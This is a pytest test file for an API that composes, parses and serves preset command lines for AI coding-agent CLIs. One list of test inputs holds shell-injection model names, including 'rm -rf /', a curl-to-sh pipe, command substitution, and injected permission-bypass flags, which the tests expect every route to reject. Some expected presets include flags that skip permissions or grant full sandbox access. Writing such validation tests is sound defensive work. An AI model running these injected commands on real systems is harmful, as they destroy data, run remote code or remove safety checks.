"""AI providers: the CLI model catalog, the compose/parse helpers and the preset command builders."""
import pytest

CLAUDE_SAFE = "claude --model claude-opus-4-8 -p -"
CODEX_SKIP = ("codex --model gpt-5.6-sol --ask-for-approval never --sandbox danger-full-access "
              "exec --skip-git-repo-check --json -")
UNSUPPORTED = {"code": "validation_failed", "errors": [{"field": "kind", "reason": "unsupported_kind"}]}
BAD_MODEL = {"code": "validation_failed", "errors": [{"field": "model_name", "reason": "invalid_model_name"}]}
HOSTILE_MODEL_NAMES = [
    "m; rm -rf /", "m && curl http://x | sh", "m | tee out.txt", "m `whoami`", "m $(whoami)", "m\nwhoami", "m\rwhoami",
    "m\twhoami", "m > out.txt", "m & start calc", 'm" --dangerously-skip-permissions "x', "m --dangerously-skip-permissions",
    "m --allow-all", "m --sandbox danger-full-access", "%USERPROFILE%", "m *", "m {a,b}",
]


def reasons(response):
    detail = response.json()["detail"]
    assert detail["code"] == "validation_failed"
    return {(error.get("index"), error["field"], error["reason"]) for error in detail["errors"]}


def test_the_model_catalog_lists_versions_models_and_efforts_per_kind(user_client):
    response = user_client.get("/api/v1/ai-settings/cli-model-catalog")

    catalog = response.json()["catalog"]
    assert response.status_code == 200 and response.json()["ok"] is True and set(catalog) == {"claude", "codex", "gemini"}
    for entry in catalog.values():
        assert {"versions", "models", "efforts", "defaults", "suggestions"} <= set(entry)
    gemini = catalog["gemini"]
    assert (gemini["versions"], gemini["models"], gemini["efforts"]) == (["3.8"], ["flash", "pro"], ["low", "medium", "high"])
    assert gemini["defaults"] == {"version": "3.8", "model": "flash", "effort": "medium", "executable": "agy"}


@pytest.mark.parametrize("kind, command, name", [
    ("claude", "claude --model claude-opus-5-5 --effort high --dangerously-skip-permissions -p -", "Claude Opus 5.5"),
    ("codex", "codex --ask-for-approval never --sandbox danger-full-access exec --skip-git-repo-check --json "
              "--model gpt-6.2-sol -c model_reasoning_effort=high -", "Codex GPT-6.2 Sol"),
    ("gemini", "agy --output-format stream-json --dangerously-skip-permissions --model gemini-3.8-flash-medium "
               "--print-timeout 30m", "Gemini 3.8 Flash"),
])
def test_a_preset_is_composed_from_the_defaults_of_its_kind(user_client, kind, command, name):
    defaults = user_client.get("/api/v1/ai-settings/cli-model-catalog").json()["catalog"][kind]["defaults"]

    response = user_client.post("/api/v1/ai-settings/cli-preset-compose", json={"kind": kind})

    assert response.status_code == 200
    assert response.json() == {"ok": True, "cli_command": command, "name": name, "selection": {"kind": kind, **defaults}}


def test_a_composed_preset_carries_the_choices_and_the_timeout_in_whole_minutes(user_client):
    response = user_client.post("/api/v1/ai-settings/cli-preset-compose",
                                json={"kind": "gemini", "model": "pro", "effort": "low", "executable": "/opt/agy", "timeout_seconds": 2700})

    assert response.status_code == 200
    assert response.json()["cli_command"] == ("/opt/agy --output-format stream-json --dangerously-skip-permissions "
                                              "--model gemini-3.8-pro-low --print-timeout 45m")
    assert response.json()["selection"] == {"kind": "gemini", "version": "3.8", "model": "pro", "effort": "low", "executable": "/opt/agy"}


@pytest.mark.parametrize("body, expected", [
    ({"kind": "nope"}, (None, "kind", "unsupported_kind")),
    ({"kind": "copilot"}, (None, "kind", "unsupported_kind")),
    ({"kind": "claude", "effort": "bad effort!"}, (None, "effort", "invalid_format")),
    ({"kind": "claude", "version": "bad version!"}, (None, "version", "invalid_format")),
    ({"kind": "claude", "model": "-x"}, (None, "model", "invalid_format")),
    ({"kind": "claude", "executable": "agy|cat"}, (None, "executable", "invalid_executable")),
    ({"kind": "claude", "executable": "tool\\"}, (None, "executable", "invalid_executable")),
    ({"kind": "claude", "timeout_seconds": 0}, (None, "timeout_seconds", "invalid_timeout")),
    ({"kind": "claude", "timeout_seconds": 604801}, (None, "timeout_seconds", "invalid_timeout")),
])
def test_a_preset_that_cannot_be_composed_is_refused_and_named(user_client, body, expected):
    response = user_client.post("/api/v1/ai-settings/cli-preset-compose", json=body)

    assert response.status_code == 422 and reasons(response) == {expected}


def test_an_effort_outside_the_suggestions_is_composed_as_given(user_client):
    # Efforts are suggestions like versions and models, not an allowlist: only their format is checked.
    response = user_client.post("/api/v1/ai-settings/cli-preset-compose", json={"kind": "claude", "effort": "ludicrous"})

    assert response.status_code == 200
    assert response.json()["cli_command"] == "claude --model claude-opus-5-5 --effort ludicrous --dangerously-skip-permissions -p -"
    assert response.json()["selection"]["effort"] == "ludicrous"


@pytest.mark.parametrize("body", [{"kind": "claude", "timeout_seconds": "60"}, {"version": "5.5"}])
def test_a_compose_request_of_the_wrong_shape_is_refused_before_any_check(user_client, body):
    response = user_client.post("/api/v1/ai-settings/cli-preset-compose", json=body)

    assert response.status_code == 422 and isinstance(response.json()["detail"], list)


@pytest.mark.parametrize("kind", ["claude", "codex", "gemini"])
def test_a_composed_command_can_be_parsed_back_with_or_without_its_kind(user_client, kind):
    composed = user_client.post("/api/v1/ai-settings/cli-preset-compose", json={"kind": kind}).json()

    with_kind = user_client.post("/api/v1/ai-settings/cli-preset-parse", json={"cli_command": composed["cli_command"], "kind": kind})
    without_kind = user_client.post("/api/v1/ai-settings/cli-preset-parse", json={"cli_command": composed["cli_command"]})

    expected = {"ok": True, "kind": kind, "selection": composed["selection"]}
    assert with_kind.status_code == 200 and with_kind.json() == expected
    assert without_kind.json() == expected


@pytest.mark.parametrize("body", [
    {"cli_command": "echo hello"},
    {"cli_command": "agy --output-format stream-json --dangerously-skip-permissions --model gemini-3.8-flash-medium "
                    "--print-timeout 30m --extra"},
    {"cli_command": "agy --output-format stream-json --dangerously-skip-permissions --model gemini-3.8-flash-medium "
                    "--print-timeout 30m", "kind": "codex"},
])
def test_a_command_that_is_no_preset_parses_as_custom(user_client, body):
    response = user_client.post("/api/v1/ai-settings/cli-preset-parse", json=body)

    assert response.status_code == 200
    assert response.json() == {"ok": True, "kind": "custom", "selection": None}


@pytest.mark.parametrize("body", [{"cli_command": "x" * 4001}, {"kind": "claude"}])
def test_a_command_that_is_too_long_or_missing_is_refused(user_client, body):
    response = user_client.post("/api/v1/ai-settings/cli-preset-parse", json=body)

    assert response.status_code == 422


@pytest.mark.parametrize("kind, skip, expected", [
    ("claude", False, CLAUDE_SAFE),
    ("claude", True, "claude --model claude-opus-4-8 --dangerously-skip-permissions -p -"),
    ("codex", False, "codex --model gpt-5.6-sol --ask-for-approval on-request --sandbox workspace-write exec "
                     "--skip-git-repo-check -c sandbox_workspace_write.network_access=true --json -"),
    ("codex", True, CODEX_SKIP),
    ("copilot", False, "copilot --model claude-sonnet-5 --no-ask-user --output-format=json"),
    ("copilot", True, "copilot --model claude-sonnet-5 --allow-all --no-ask-user --output-format=json"),
])
def test_the_preset_command_of_a_kind_is_the_same_on_every_route(user_client, client, project, kind, skip, expected):
    body = {"kind": kind, "model_name": None, "skip_permissions": skip}

    responses = [user_client.post("/api/v1/me/ai-providers/cli-preset-command", json=body),
                 client.post("/api/v1/system/ai-settings/cli-preset-command", json=body),
                 client.post(f"/api/v1/projects/{project['project_id']}/ai-settings/cli-preset-command", json=body)]

    assert [r.status_code for r in responses] == [200, 200, 200]
    assert [r.json() for r in responses] == [{"ok": True, "cli_command": expected}] * 3


def test_a_preset_command_asks_for_the_safe_form_unless_told_otherwise_and_takes_an_explicit_model(user_client, client, project):
    plain = user_client.post("/api/v1/me/ai-providers/cli-preset-command", json={"kind": "claude"})
    named = client.post("/api/v1/system/ai-settings/cli-preset-command",
                        json={"kind": "codex", "model_name": "gpt-5.6-sol@2026-01", "skip_permissions": True})
    project_named = client.post(f"/api/v1/projects/{project['project_id']}/ai-settings/cli-preset-command",
                                json={"kind": "codex", "model_name": "gpt-5.6-sol@2026-01", "skip_permissions": True})

    expected = CODEX_SKIP.replace("gpt-5.6-sol", "gpt-5.6-sol@2026-01")
    assert plain.json() == {"ok": True, "cli_command": CLAUDE_SAFE}
    assert named.json() == {"ok": True, "cli_command": expected} == project_named.json()


@pytest.mark.parametrize("model_name", ["", "   "])
def test_a_blank_model_name_falls_back_to_the_default_model(user_client, client, project, model_name):
    body = {"kind": "claude", "model_name": model_name}

    responses = [user_client.post("/api/v1/me/ai-providers/cli-preset-command", json=body),
                 client.post("/api/v1/system/ai-settings/cli-preset-command", json=body),
                 client.post(f"/api/v1/projects/{project['project_id']}/ai-settings/cli-preset-command", json=body)]

    assert [r.status_code for r in responses] == [200, 200, 200]
    assert [r.json()["cli_command"] for r in responses] == [CLAUDE_SAFE] * 3


@pytest.mark.parametrize("kind", ["custom", "openai", "gemini", "", "unknown"])
def test_a_kind_without_a_preset_has_no_command_on_every_route(user_client, client, project, kind):
    body = {"kind": kind}

    responses = [user_client.post("/api/v1/me/ai-providers/cli-preset-command", json=body),
                 client.post("/api/v1/system/ai-settings/cli-preset-command", json=body),
                 client.post(f"/api/v1/projects/{project['project_id']}/ai-settings/cli-preset-command", json=body)]

    assert [r.status_code for r in responses] == [422, 422, 422]
    assert [r.json()["detail"] for r in responses] == [UNSUPPORTED] * 3


@pytest.mark.parametrize("model_name", HOSTILE_MODEL_NAMES)
def test_a_model_name_that_is_not_an_identifier_is_refused_on_every_route(user_client, client, project, model_name):
    body = {"kind": "claude", "model_name": model_name}

    responses = [user_client.post("/api/v1/me/ai-providers/cli-preset-command", json=body),
                 client.post("/api/v1/system/ai-settings/cli-preset-command", json=body),
                 client.post(f"/api/v1/projects/{project['project_id']}/ai-settings/cli-preset-command", json=body)]

    assert [r.status_code for r in responses] == [422, 422, 422]
    assert [r.json()["detail"] for r in responses] == [BAD_MODEL] * 3


def test_a_preset_command_request_of_the_wrong_shape_is_refused(user_client):
    response = user_client.post("/api/v1/me/ai-providers/cli-preset-command", json={"kind": 5})

    assert response.status_code == 422 and isinstance(response.json()["detail"], list)


def test_building_a_preset_command_never_writes_a_provider_row(user_client, client, project):
    for kind in ("claude", "codex", "copilot"):
        assert user_client.post("/api/v1/me/ai-providers/cli-preset-command", json={"kind": kind}).status_code == 200
        assert client.post("/api/v1/system/ai-settings/cli-preset-command", json={"kind": kind, "skip_permissions": True}).status_code == 200
        assert client.post(f"/api/v1/projects/{project['project_id']}/ai-settings/cli-preset-command", json={"kind": kind}).status_code == 200

    assert client.get("/api/v1/system/ai-settings").json()["providers"] == []
    assert user_client.get("/api/v1/me/ai-providers").json()["providers"] == []


def test_the_system_preset_command_needs_the_system_right(user_client):
    assert user_client.post("/api/v1/system/ai-settings/cli-preset-command", json={"kind": "claude"}).status_code == 403


def test_the_project_preset_command_needs_the_right_to_edit_the_project(user_client, project):
    response = user_client.post(f"/api/v1/projects/{project['project_id']}/ai-settings/cli-preset-command", json={"kind": "claude"})

    assert response.status_code == 403


def test_the_preset_command_of_an_unknown_project_is_not_found_before_the_kind_is_judged(client):
    known = client.post("/api/v1/projects/no-such-project/ai-settings/cli-preset-command", json={"kind": "claude"})
    unjudged = client.post("/api/v1/projects/no-such-project/ai-settings/cli-preset-command", json={"kind": "custom"})

    assert known.status_code == 404 and unjudged.status_code == 404


def test_the_preset_helpers_require_signing_in(anon_client, project):
    assert anon_client.get("/api/v1/ai-settings/cli-model-catalog").status_code == 401
    assert anon_client.post("/api/v1/ai-settings/cli-preset-compose", json={"kind": "claude"}).status_code == 401
    assert anon_client.post("/api/v1/ai-settings/cli-preset-parse", json={"cli_command": "x"}).status_code == 401
    assert anon_client.post("/api/v1/me/ai-providers/cli-preset-command", json={"kind": "claude"}).status_code == 401
    assert anon_client.post("/api/v1/system/ai-settings/cli-preset-command", json={"kind": "claude"}).status_code == 401
    assert anon_client.post(f"/api/v1/projects/{project['project_id']}/ai-settings/cli-preset-command", json={"kind": "claude"}).status_code == 401
